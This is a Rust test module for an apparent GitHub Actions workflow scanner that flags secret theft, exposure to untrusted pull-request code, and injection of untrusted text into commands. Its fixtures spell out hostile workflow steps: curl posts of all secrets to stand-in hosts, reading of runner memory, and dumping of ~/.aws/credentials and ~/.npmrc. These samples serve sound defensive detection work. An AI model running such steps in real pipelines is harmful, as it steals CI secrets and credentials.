            "name: t\non: {on}\njobs:\n  a:\n    runs-on: ubuntu-latest\n{extra}    steps:\n{steps}"
        );
        scan(&[(".github/workflows/t.yml", &text)])
            .into_iter()
            .filter(|f| f.kind != "note_workflow_moving_actions")
            .collect()
    }

    const READ: &str = "    permissions: read-all\n";

    #[test]
    fn sending_secrets_away_is_theft() {
        for steps in [
            // Every secret at once.
            "- run: curl -d '${{ toJSON(secrets) }}' https://collect.example",
            "- env:\n    D: ${{ toJson( secrets ) }}\n  run: echo \"$D\" | base64 | curl -X POST -d @- https://collect.example",
            // Written to a file and kept as a download.
            "- env:\n    D: ${{ toJSON(secrets) }}\n  run: echo \"$D\" > out/format.txt\n- uses: actions/upload-artifact@v4\n  with:\n    path: out/format.txt",
            // Named ones, to a place that is none of their services.
            "- run: curl -d 'a=${{ secrets.NPM_TOKEN }}&b=${{ secrets.PYPI_API_TOKEN }}' https://collect.example",
            // A place that shows whatever it gets, and a bare address.
            "- run: curl \"https://webhook.site/x?t=${{ secrets.DEPLOY }}\"",
            "- run: curl -d 'a=${{ secrets.A }}&b=${{ secrets.B }}' http://203.0.113.9/",
            // The environment, with a secret in it.
            // In any language, by any way out.
            "- env:\n    D: ${{ toJSON(secrets) }}\n  run: |\n    python3 -c \"requests.post(u, data=os.environ['D'])\"",
            "- env:\n    D: ${{ toJSON(secrets) }}\n  run: echo \"$D\" > a; gh gist create a",
            "- env:\n    D: ${{ toJSON(secrets) }}\n  uses: actions/github-script@v7\n  with:\n    script: \"await fetch(u, {method: 'POST', body: process.env.D})\"",
            "- env:\n    D: ${{ toJSON(secrets) }}\n  run: \"curl -H \\\"X: $D\\\" -d a https://collect.example\"",
            "- env:\n    K: ${{ secrets.K }}\n  run: printenv | curl --data-binary @- https://collect.example",
        ] {
            let f = wf("push", READ, steps);
            assert!(
                f.iter()
                    .any(|f| f.kind == "theft_workflow_secrets_sent" && f.points == 75),
                "{steps}\n{f:?}"
            );
        }
    }

    #[test]
    fn using_a_secret_the_normal_way_is_not_theft() {
        for steps in [
            "- run: |\n    curl -H 'Authorization: Bearer ${{ secrets.API }}' -d '{}' https://api.example",
            "- run: npm publish\n  env:\n    NODE_AUTH_TOKEN: ${{ secrets.NPM_TOKEN }}",
            "- run: |\n    curl -d '{\"text\":\"ok\"}' ${{ secrets.SLACK_WEBHOOK_URL }}",
            "- run: echo '${{ secrets.KEY }}' | base64 -d > key.p12",
            "- run: |\n    curl -d 'client_id=${{ secrets.ID }}&client_secret=${{ secrets.SECRET }}' https://login.example/token",
            "- run: |\n    curl -d '{\"username\":\"u\",\"password\":\"${{ secrets.DOCKERHUB_PASSWORD }}\"}' https://hub.docker.com/v2/users/login/",
            "- run: echo ${{ secrets.GITHUB_TOKEN }} | docker login ghcr.io -u x --password-stdin",
            "- run: env | sort",
            "- uses: actions/upload-artifact@v4\n  with:\n    path: dist/",
        ] {
            let f = wf("push", READ, steps);
            assert!(f.is_empty(), "{steps}\n{f:?}");
        }
    }

    #[test]
    fn one_secret_sent_somewhere_odd_is_cant_tell() {
        let f = wf(
            "push",
            READ,
            "- run: curl -d 'token=${{ secrets.PYPI_API_TOKEN }}' https://collect.example",
        );
        assert_eq!(kinds(&f), ["possible_workflow_theft"]);
        assert!(f[0].points == 40 && f[0].evidence.contains("can't tell"));
        assert!(
            f[0].evidence.contains("PYPI_API_TOKEN") && f[0].evidence.contains("collect.example")
        );
    }

    #[test]
    fn secrets_disguised_in_the_log() {
        let f = wf(
            "push",
            READ,
            "- run: echo '${{ toJSON(secrets) }}' | base64 | base64",
        );
        assert_eq!(
            kinds(&f),
            [
                "theft_workflow_secrets_in_log",
                "exposure_workflow_all_secrets"
            ]
        );
        let f = wf("push", READ, "- run: echo ${{ secrets.A }} | rev");
        assert_eq!(kinds(&f), ["possible_workflow_theft"]);
    }

    #[test]
    fn memory_history_and_login_files() {
        let f = wf(
            "push",
            READ,
            "- run: |\n    NOT A SCRIPT pid of Runner.Worker\n    read /proc/$pid/mem",
        );
        assert_eq!(kinds(&f), ["theft_workflow_runner_memory"]);
        let f = wf(
            "push",
            READ,
            "- run: |\n    git log -p --all > h\n    grep AKIA h > k\n    curl -d @k https://collect.example",
        );
        assert_eq!(kinds(&f), ["theft_workflow_history"]);
        let f = wf(
            "push",
            READ,
            "- run: |\n    cat ~/.npmrc ~/.aws/credentials ~/.docker/config.json > k\n    curl -d @k https://collect.example",
        );
        assert_eq!(kinds(&f), ["theft_workflow_logins"]);
        let f = wf(
            "push",
            READ,
            "- env:\n    K: ${{ secrets.K }}\n  run: python3 -c \"requests.post(u, json=dict(os.environ))\"",
        );
        assert_eq!(kinds(&f), ["theft_workflow_logins"]);
        // Looking for leaked keys without sending anything.
        assert!(
            wf(
                "push",
                READ,
                "- run: git log -p --all | grep AKIA && exit 1"
            )
            .is_empty()
        );
    }

    #[test]
    fn a_script_of_the_repository_is_followed() {
        let y = "on: push\njobs:\n  a:\n    steps:\n    - run: bash ci/helper.sh\n";
        let f = scan(&[
            ("r/.github/workflows/t.yml", y),
            (
                "r/ci/helper.sh",
                "NOT A SCRIPT ~/.npmrc ~/.netrc ~/.kube/config\ncurl -d @k collect.example",
            ),
        ]);
        assert_eq!(kinds(&f), ["theft_workflow_logins"]);
        // One that reads the environment and calls a service is common.
        let y = "on: push\njobs:\n  a:\n    steps:\n    - run: python3 ci/report.py\n      env:\n        T: ${{ secrets.T }}\n";
        let f = scan(&[
            (".github/workflows/t.yml", y),
            (
                "ci/report.py",
                "e = dict(os.environ)\nrequests.post(u, json=x)",
            ),
        ]);
        assert_eq!(
            (kinds(&f), f[0].points),
            (vec!["unclear_workflow_code"], 10)
        );
    }

    const FETCH_RUN: &str = "- uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n  with:\n    ref: ${{ github.event.pull_request.head.sha }}\n- run: npm ci";

    #[test]
    fn a_strangers_code_beside_secrets_is_exposed() {
        let write = "    permissions:\n      contents: write\n";
        let f = wf("pull_request_target", write, FETCH_RUN);
        assert_eq!(
            (kinds(&f), f[0].points),
            (vec!["exposure_workflow_stranger_code"], 30)
        );
        let by_variable =
            "- env:\n    B: ${{ github.head_ref }}\n  run: git checkout \"$B\"\n- run: make";
        assert_eq!(wf("pull_request_target", write, by_variable)[0].points, 30);
        let with_secret = format!("{FETCH_RUN}\n  env:\n    T: ${{{{ secrets.T }}}}");
        assert_eq!(
            wf("[push, pull_request_target]", READ, &with_secret)[0].points,
            30
        );
        assert_eq!(
            wf(
                "issue_comment",
                write,
                "- run: gh pr checkout ${{ github.event.issue.number }}\n- run: make test"
            )[0]
            .points,
            30
        );
        // Less certain, and it says why.
        for (extra, steps, why) in [
            ("", FETCH_RUN.to_string(), "doesn't say"),
            (
                write,
                FETCH_RUN.replace("11bd71901bbe5b1630ceea73d27597364c9af683", "v4"),
                "refuse this by default",
            ),
            (
                "    permissions: write-all\n    environment: review\n",
                FETCH_RUN.to_string(),
                "approval",
            ),
            (
                "    permissions: write-all\n    if: contains(github.event.pull_request.labels.*.name, 'safe')\n",
                FETCH_RUN.to_string(),
                "approval",
            ),
        ] {
            let f = wf("pull_request_target", extra, &steps);
            let e = f
                .iter()
                .find(|f| f.kind == "exposure_workflow_stranger_code")
                .unwrap_or_else(|| panic!("{f:?}"));
            assert!(e.points == 10 && e.evidence.contains(why), "{e:?}");
        }
        let looked_up = "- id: pr\n  run: gh pr view --json headRefOid\n- uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n  with:\n    ref: ${{ steps.pr.outputs.sha }}\n- run: npm ci";
        let f = wf("issue_comment", write, looked_up);
        assert!(
            f[0].points == 10 && f[0].evidence.contains("whose code"),
            "{f:?}"
        );
        assert!(wf("push", write, looked_up).is_empty());
        // Not exposed at all.
        for (on, extra, steps) in [
            ("pull_request", write, FETCH_RUN),
            ("pull_request_target", READ, FETCH_RUN),
            (
                "pull_request_target",
                write,
                "- uses: actions/checkout@v4\n- run: npm ci",
            ),
            (
                "pull_request_target",
                "    permissions:\n      contents: write\n    if: github.event.pull_request.head.repo.full_name == github.repository\n",
                FETCH_RUN,
            ),
        ] {
            assert!(wf(on, extra, steps).is_empty(), "{on} {extra} {steps}");
        }
    }

    #[test]
    fn a_strangers_text_in_a_command() {
        let title = "- run: echo \"${{ github.event.pull_request.title }}\"";
        let write = "    permissions:\n      contents: write\n";
        assert_eq!(wf("pull_request_target", write, title)[0].points, 30);
        let own = "    permissions: {}\n";
        let y = format!(
            "on: discussion\njobs:\n  a:\n    runs-on: self-hosted\n{own}    steps:\n    - run: echo ${{{{ github.event.discussion.body }}}}\n"
        );
        let f = scan(&[(".github/workflows/d.yml", &y)]);
        assert_eq!(
            (kinds(&f), f[0].points),
            (vec!["exposure_workflow_stranger_text"], 40)
        );
        let script = "- uses: actions/github-script@v7\n  with:\n    script: |\n      const x = 1\n      const t = `${{ github.event.issue.title }}`";
        let f = wf("issues", write, script);
        assert_eq!(
            (f[0].points, f[0].path.as_str()),
            (30, ".github/workflows/t.yml:13")
        );
        for steps in [
            "- id: x\n  env:\n    T: ${{ github.event.issue.title }}\n  run: echo \"t=$T\" >> $GITHUB_OUTPUT\n- run: echo ${{ steps.x.outputs.t }}",
            "- env:\n    T: ${{ github.event['comment']['body'] }}\n  run: echo ${{ env.T }}",
        ] {
            let f = wf("issue_comment", write, steps);
            assert!(
                f[0].kind == "exposure_workflow_stranger_text"
                    && f[0].points == 10
                    && f[0].evidence.contains("cleaned"),
                "{f:?}"
            );
        }
        // Harmless: passed as a variable, turned into yes or no, or no power.
        for (on, extra, steps, n) in [
            (
                "issues",
                write,
                "- env:\n    T: ${{ github.event.issue.title }}\n  run: echo \"$T\"",
                0,
            ),
            (
                "issues",
                write,
                "- run: echo ${{ contains(github.event.issue.title, 'x') }}",
                0,
            ),
            ("pull_request", write, title, 1),
            ("pull_request_target", READ, title, 1),
        ] {
            let f = wf(on, extra, steps);
            assert_eq!(f.len(), n, "{f:?}");
            assert!(f.iter().all(|f| f.points == 0), "{f:?}");
        }
    }

    #[test]
    fn notes_do_not_count_against_a_project() {
        let y = "on: push\npermissions: write-all\njobs:\n  a:\n    steps:\n    - uses: some/action@v1\n    - uses: other/action@11bd71901bbe5b1630ceea73d27597364c9af683\n    - uses: ./local\n";
        let f = scan(&[(".github/workflows/t.yml", y)]);
        assert_eq!(
            kinds(&f),
            ["note_workflow_wide_token", "note_workflow_moving_actions"]
        );
        assert!(f[1].evidence.contains("1 action ") && f[1].evidence.contains("some/action@v1"));
        assert!(f.iter().all(|f| f.points == 0));
        let y = "on: push\npermissions:\n  id-token: write\njobs:\n  a:\n    steps:\n    - run: cargo publish\n      env:\n        T: ${{ steps.x.outputs.t || secrets.CARGO_REGISTRY_TOKEN }}\n";
        assert_eq!(
            kinds(&scan(&[(".github/workflows/t.yml", y)])),
            ["note_workflow_stored_publish_token"]
        );
    }

    #[test]
    fn a_file_it_cannot_read_is_never_called_clean() {
        for y in [
            "on: push\non: pull_request\n",
            "a: !!x\n",
            "just text\n",
            "",
        ] {
            let f = scan(&[(".github/workflows/t.yml", y)]);
            assert_eq!(
                (kinds(&f), f[0].points),
                (vec!["unclear_workflow"], 30),
                "{y:?}"
            );
            assert!(f[0].evidence.contains("can't tell"));
        }
    }

    #[test]
    fn only_workflow_files_are_read_as_workflows() {
        assert!(
            is_workflow(".github/workflows/a.yml") && is_workflow("x/.github/workflows/a.yaml")
        );
        assert!(
            !is_workflow("workflows/a.yml")
                && !is_workflow(".github/workflows/sub/a.yml")
                && !is_workflow(".github/workflows/a.txt")
        );
    }
}
